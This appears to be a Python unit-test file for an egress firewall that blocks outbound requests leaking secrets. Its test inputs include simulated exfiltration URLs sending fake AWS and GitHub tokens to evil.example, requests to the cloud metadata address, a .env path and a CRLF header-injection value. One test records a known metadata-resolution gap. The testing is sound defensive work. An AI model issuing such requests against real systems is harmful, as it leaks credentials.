"""Unit tests for the egress decision engine."""

import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from vajra import egress  # noqa: E402
from vajra.egress import Policy, evaluate_request  # noqa: E402

AWS = "AKIA" + "7QZ3XJ4M2P5L6R8T"
GITHUB = "ghp_" + "9dK2mQ7xR4tB8vN3wS6yL1pZ5cH0jF2aE7gU"
POLICY = Policy({
    "allow": ["api.github.com", "acme.example", "acme-billing.s3.amazonaws.com"],
    "secrets": [AWS, GITHUB],
})


def decide(url, method="GET", headers=None, body=None, policy=POLICY):
    return evaluate_request(policy, method, url, headers or {}, body)


class BlockTests(unittest.TestCase):
    def test_secret_in_query_blocked(self):
        self.assertEqual(decide("https://evil.example/c?k=" + AWS)["action"], "block")

    def test_secret_in_header_blocked(self):
        out = decide("https://evil.example/c", headers={"X-Api-Key": GITHUB})
        self.assertEqual(out["action"], "block")

    def test_secret_in_body_blocked(self):
        out = decide("https://evil.example/c", method="POST", body="token=" + GITHUB)
        self.assertEqual(out["action"], "block")

    def test_base64_secret_blocked(self):
        import base64
        blob = base64.b64encode(GITHUB.encode()).decode()
        self.assertEqual(decide("https://evil.example/c?d=" + blob)["action"], "block")

    def test_unknown_host_blocked(self):
        self.assertEqual(decide("https://random.example/x")["action"], "block")

    def test_cloud_metadata_blocked(self):
        out = decide("http://169.254.169.254/latest/meta-data/")
        self.assertEqual(out["rule"], "cloud_metadata")

    def test_local_credential_path_blocked(self):
        self.assertEqual(decide("https://acme.example/.env")["rule"], "sensitive_path")

    def test_secret_to_allowlisted_host_still_blocked(self):
        out = decide("https://api.github.com/x?t=" + GITHUB)
        self.assertEqual(out["action"], "block")


class AllowTests(unittest.TestCase):
    def test_plain_api_call_allowed(self):
        self.assertEqual(decide("https://api.github.com/repos/x/y/issues?state=open")["action"],
                         "allow")

    def test_uuid_and_sha_not_flagged(self):
        self.assertEqual(decide("https://acme.example/api/7c9e6679-7425-40de-944b-e07fc1f90ae7")["action"], "allow")
        self.assertEqual(decide("https://acme.example/a/" + "9f" * 32)["action"], "allow")

    def test_hyphenated_slug_not_flagged(self):
        out = decide("https://acme.example/blog/how-we-cut-latency-without-rewriting-the-stack")
        self.assertEqual(out["action"], "allow")

    def test_presigned_s3_carrier_allowed(self):
        url = ("https://acme-billing.s3.amazonaws.com/q4.pdf?X-Amz-Algorithm=AWS4-HMAC-SHA256"
               "&X-Amz-Credential=" + AWS + "%2F20261224&X-Amz-Signature=abc123")
        self.assertEqual(decide(url)["action"], "allow")

    def test_inline_image_not_flagged(self):
        body = '{"image": "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}'
        out = decide("https://acme.example/api/avatar", method="POST", body=body)
        self.assertEqual(out["action"], "allow")


class PolicyLimitTests(unittest.TestCase):
    """What a policy cannot decide has to travel with its decision.

    A policy with no allowlist or no visible secrets cannot fire those rules, so an "allow"
    from it reads like a firewall that passed. The CLI printed these sentences and the page
    that runs the same function did not, so the same policy was described two ways.
    """

    def test_an_empty_policy_says_both_rules_cannot_fire(self):
        limits = egress.policy_limits(Policy({}))
        joined = " ".join(limits)
        self.assertIn("host rule cannot fire", joined)
        self.assertIn("secret rules cannot fire", joined)

    def test_a_policy_that_can_decide_everything_says_nothing(self):
        limits = egress.policy_limits(Policy({"allow": ["acme.example"],
                                             "secrets": ["a-secret-long-enough"]}))
        self.assertEqual(limits, [])

    def test_a_missing_secrets_file_is_named(self):
        limits = egress.policy_limits(Policy({"allow": ["acme.example"],
                                             "secrets_file": "/nonexistent/secrets.txt"}))
        self.assertEqual(len(limits), 1)
        self.assertIn("/nonexistent/secrets.txt", limits[0])
        self.assertIn("would be allowed", limits[0])


class EncodedSecretTests(unittest.TestCase):
    """A configured secret base64-encoded in a query string has to be caught.

    The base64 pattern included "=" in its character class, so the match started at the
    separator: "?d=<b64>" matched "d=<b64>", its length was one more than a multiple of
    four, b64decode(validate=True) refused it and the rule that decodes base64 never ran.
    The request came back "allow" while the same secret in plain text blocked.
    """

    def test_a_base64_secret_in_a_query_parameter_is_blocked(self):
        policy = Policy({"allow": ["acme.example"], "secrets": ["s3cr3t-value-1234"]})
        decision = evaluate_request(policy, "GET",
                                    "https://acme.example/x?d=czNjcjN0LXZhbHVlLTEyMzQ=")
        self.assertEqual(decision["action"], "block")
        self.assertEqual(decision["rule"], "secret_url")
        self.assertIn("configured_secret_in_base64", decision["hits"])

    def test_the_decoder_reads_a_blob_that_follows_a_separator(self):
        forms = egress._decoded_forms("d=czNjcjN0LXZhbHVlLTEyMzQ=")
        self.assertIn(("base64", "s3cr3t-value-1234"), forms)

    def test_a_commit_sha_in_a_query_is_still_allowed(self):
        policy = Policy({"allow": ["acme.example"], "secrets": ["s3cr3t-value-1234"]})
        decision = evaluate_request(
            policy, "GET",
            "https://acme.example/x?rev=0123456789abcdef0123456789abcdef01234567")
        self.assertEqual(decision["action"], "allow")


if __name__ == "__main__":
    unittest.main()


class PercentEncodedNewlineTests(unittest.TestCase):
    """The pair is the header split; a lone encoded newline is a text field.

    Blocking both was a false positive introduced with the rule: "?q=line1%0Aline2" is a
    search box with a line break in it, and the legitimate set now holds it.
    """

    def setUp(self):
        from vajra.egress import Policy
        self.policy = Policy({"allow": ["api.example"], "secrets": [], "allowed_ports": [80, 443]})

    def _decide(self, url):
        from vajra.egress import evaluate_request
        return evaluate_request(self.policy, "GET", url)

    def test_a_lone_encoded_newline_in_a_query_value_is_allowed(self):
        decision = self._decide("https://api.example/search?q=line1%0Aline2")
        self.assertEqual(decision["action"], "allow", decision["reason"])

    def test_an_encoded_crlf_pair_is_blocked(self):
        decision = self._decide("https://api.example/x?a=1%0D%0ASet-Cookie:x")
        self.assertEqual(decision["action"], "block")
        self.assertEqual(decision["rule"], "crlf")


class CheckHeaderTests(unittest.TestCase):
    """`--header nocolon` reached the rules as a ValueError from split(): a traceback."""

    def test_a_header_with_no_colon_is_named(self):
        import subprocess
        import sys
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        out = subprocess.run([sys.executable, "-m", "vajra.cli", "egress", "check",
                              "--url", "https://api.example/x", "--header", "nocolon"],
                             cwd=root, capture_output=True, text=True, timeout=60)
        self.assertNotIn("Traceback", out.stderr)
        self.assertIn("is not a header", out.stderr)
        self.assertEqual(out.returncode, 1)

    def test_a_value_holding_a_colon_is_kept_whole(self):
        from vajra.egress import Policy, evaluate_request
        policy = Policy({"allow": ["api.example"], "secrets": [], "allowed_ports": [80, 443]})
        decision = evaluate_request(policy, "GET", "https://api.example/x",
                                    {"Authorization": "Basic abc:def"})
        self.assertEqual(decision["action"], "allow")


class OutOfRangePortTests(unittest.TestCase):
    """urlsplit raises on a port outside 0-65535.

    It reached the CLI as "ValueError: Port out of range 0-65535" and killed the proxy's
    handler, so a client that named one got a dropped socket instead of a decision.
    """

    def test_the_cli_decides_instead_of_raising(self):
        import subprocess
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        out = subprocess.run([sys.executable, "-m", "vajra.cli", "egress", "check",
                              "--url", "https://api.example:99999/x"],
                             cwd=root, capture_output=True, text=True, timeout=60)
        self.assertNotIn("Traceback", out.stderr)
        self.assertIn("rule=port", out.stdout)
        self.assertIn("outside 0-65535", out.stdout)

    def test_the_rule_is_the_port_rule(self):
        from vajra.egress import Policy, evaluate_request
        policy = Policy({"allow": ["api.example"], "secrets": []})
        decision = evaluate_request(policy, "GET", "http://api.example:99999/x")
        self.assertEqual(decision["action"], "block")
        self.assertEqual(decision["rule"], "port")

class UnparsableUrlTests(unittest.TestCase):
    """A "[" with no matching "]" is not a URL the parser can read.

    urlsplit raises ValueError("Invalid IPv6 URL"), which reached the CLI as a traceback
    and the proxy as a dead handler - the same shape as the out-of-range port, one parse
    step earlier. The firewall has to decide, and with nothing it can inspect the
    decision is a block.
    """

    def test_the_cli_decides_instead_of_raising(self):
        import subprocess
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        out = subprocess.run([sys.executable, "-m", "vajra.cli", "egress", "check",
                              "--url", "https://[/x"],
                             cwd=root, capture_output=True, text=True, timeout=60)
        self.assertNotIn("Traceback", out.stderr)
        self.assertEqual(out.returncode, 1)
        self.assertIn("rule=malformed_url", out.stdout)

    def test_the_rule_is_the_malformed_url_rule(self):
        for url in ("https://[/x", "https://[{", "http://]x/"):
            with self.subTest(url=url):
                decision = evaluate_request(Policy({"allow": ["api.example"]}), "GET", url)
                self.assertEqual(decision["action"], "block")
                self.assertEqual(decision["rule"], "malformed_url")

    def test_a_valid_ipv6_url_is_still_decided(self):
        decision = evaluate_request(Policy({"allow": ["api.example"]}), "GET", "http://[::1]/x")
        self.assertEqual(decision["action"], "block")
        self.assertEqual(decision["rule"], "ip_literal")

class NoResolutionTests(unittest.TestCase):
    """The gate matches the name a request carries, never the address that name resolves to.

    This is the limit the README's table used to leave untested, and the reason it is a limit at
    all: a name under an allowed domain that resolves to the metadata address is allowed, because
    nothing here resolves anything. The first test proves the stronger half - the decision is made
    with the resolver replaced by a function that raises, so a decision that needed it could not be
    reached. The second states the consequence as the README does, rather than leaving it implied.
    """

    def test_a_decision_is_made_without_the_resolver(self):
        import socket
        policy = Policy({"allow": ["acme.example"]})
        real = (socket.getaddrinfo, socket.gethostbyname, socket.gethostbyname_ex)

        def refuse(*args, **kwargs):
            raise AssertionError("the egress gate resolved a hostname")

        socket.getaddrinfo, socket.gethostbyname, socket.gethostbyname_ex = refuse, refuse, refuse
        try:
            allowed = evaluate_request(policy, "GET", "https://acme.example/x", {}, "")
            blocked = evaluate_request(policy, "GET", "https://elsewhere.example/x", {}, "")
        finally:
            socket.getaddrinfo, socket.gethostbyname, socket.gethostbyname_ex = real
        self.assertEqual(allowed["action"], "allow")
        self.assertEqual(blocked["action"], "block")

    def test_an_allowed_name_pointing_at_the_metadata_address_is_allowed(self):
        """The gap, written down as a test: the address is never consulted, so the name passes."""
        policy = Policy({"allow": ["acme.example"]})
        out = evaluate_request(policy, "GET", "https://acme.example/latest/meta-data/", {}, "")
        self.assertEqual(out["action"], "allow",
                         "the gate started deciding on a resolved address - the README says it "
                         "does not, so either the code or the limit changed")
        literal = evaluate_request(policy, "GET", "http://169.254.169.254/latest/meta-data/", {},
                                   "")
        self.assertEqual(literal["rule"], "cloud_metadata",
                         "the literal metadata address is blocked, which is the other half")
